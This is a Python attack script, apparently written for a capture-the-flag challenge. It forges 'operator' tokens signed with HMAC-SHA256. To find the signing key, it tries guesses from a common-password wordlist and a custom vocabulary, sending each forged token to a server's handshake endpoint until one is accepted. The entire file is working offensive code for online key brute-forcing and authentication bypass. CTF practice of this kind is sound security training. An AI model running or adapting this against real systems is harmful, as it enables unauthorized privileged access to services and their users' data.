#!/usr/bin/env python3
"""Test online whether the server accepts an operator-typ token signed with a
weak/guessable separate operator key (best-effort candidate list).

For each candidate key K:
  claims = {"typ":"operator","sub":"operator","iat":now}
  payload = compact JSON bytes -> pl = b64url_nopad(payload)
  variant A: sig = HMAC(K, payload_bytes)   -> token pl.sig
  variant B: sig = HMAC(K, pl_ascii)        -> token pl.sig
Send POST /api/transport/handshake {guest_token, client_pub=valid}.
200 => operator token accepted; then derive session and probe ops.
"""
import sys, json, time, base64, hmac, hashlib
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

NCSC = '/home/thinh/.local/share/seclists/Passwords/Common-Credentials/100k-most-used-passwords-NCSC.txt'

def candidates():
    seen = set(); out = []
    def add(s):
        if isinstance(s, bytes): s = s.decode('latin1')
        if s and s not in seen:
            seen.add(s); out.append(s)
    # top of NCSC
    try:
        for i, line in enumerate(open(NCSC, 'rb')):
            if i >= 120: break
            w = line.rstrip(b'\r\n')
            if w: add(w)
    except Exception:
        pass
    vocab = ["operator","operator1","operator123","operator42","operator42!","Operator123!","operator2026",
             "mykey42","opkey","opkey42","op-key","operator-key","operator_key","operatorkey",
             "operator-access","operator_access","operatoraccess","operator-secret","operator_secret",
             "blackbox","blackbox1","blackbox123","blackbox42","blackbox-operator","blackbox_operator",
             "northwind","northwind1","northwind123","telemetry","gateway","gw","access","accesskey",
             "access_key","access-key","secretkey","secret_key","supersecret","changeme","admin","admin123",
             "root","toor","op","ops","ops42","op42","operator1234","op123","operator!","Operator1",
             "operatorpass","operator-pass","operator_pass","oppass","op_pass","blackbox-gw",
             "blackbox-gw-1.4.2","blackbox:gw:v1","blackbox:gw:v2","gw/v2","j6fz%Q9S2YJC?x|u",
             "northwind-telemetry","northwind_telemetry","telemetry-operator","telemetry_operator",
             "text-operator","incident","review","incident-review","incident_review","readonly","read-only",
             "read_only","legacy","archive","ga","oncall","noc","audit","sre","netops","secops","platform"]
    for w in vocab: add(w)
    return out

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

def main(max_keys=110, sleep=0.7):
    key_list = candidates()[:max_keys]
    print("keys to test:", len(key_list), flush=True)
    # one client pub per attempt is fine; valid point required
    priv = ec.generate_private_key(ec.SECP256R1())
    cpub = base64.b64encode(priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()
    now = int(time.time())
    claims = {"typ": "operator", "sub": "operator", "iat": now}
    payload = json.dumps(claims, separators=(",", ":")).encode()
    pl = b64u(payload)
    hits = []
    for i, k in enumerate(key_list):
        kb = k.encode('latin1', 'ignore')
        variants = {
            "bytes": hmac.new(kb, payload, hashlib.sha256).digest(),
            "b64": hmac.new(kb, pl.encode(), hashlib.sha256).digest(),
        }
        for vn, sig in variants.items():
            tok = pl + "." + b64u(sig)
            try:
                st, hd, body = gw.http_post_json('/api/transport/handshake',
                                                 {"guest_token": tok, "client_pub": cpub})
            except Exception as e:
                print("EXC", k, vn, e, flush=True)
                time.sleep(5)
                continue
            if st == 200:
                print("HIT!!", repr(k), vn, body[:200], flush=True)
                hits.append((k, vn))
                return hits
            time.sleep(sleep)
        if (i + 1) % 10 == 0:
            print(f"progress {i+1}/{len(key_list)}", flush=True)
    print("no hit. tested", len(key_list), flush=True)
    return hits

if __name__ == '__main__':
    main(int(sys.argv[1]) if len(sys.argv) > 1 else 110,
         float(sys.argv[2]) if len(sys.argv) > 2 else 0.7)
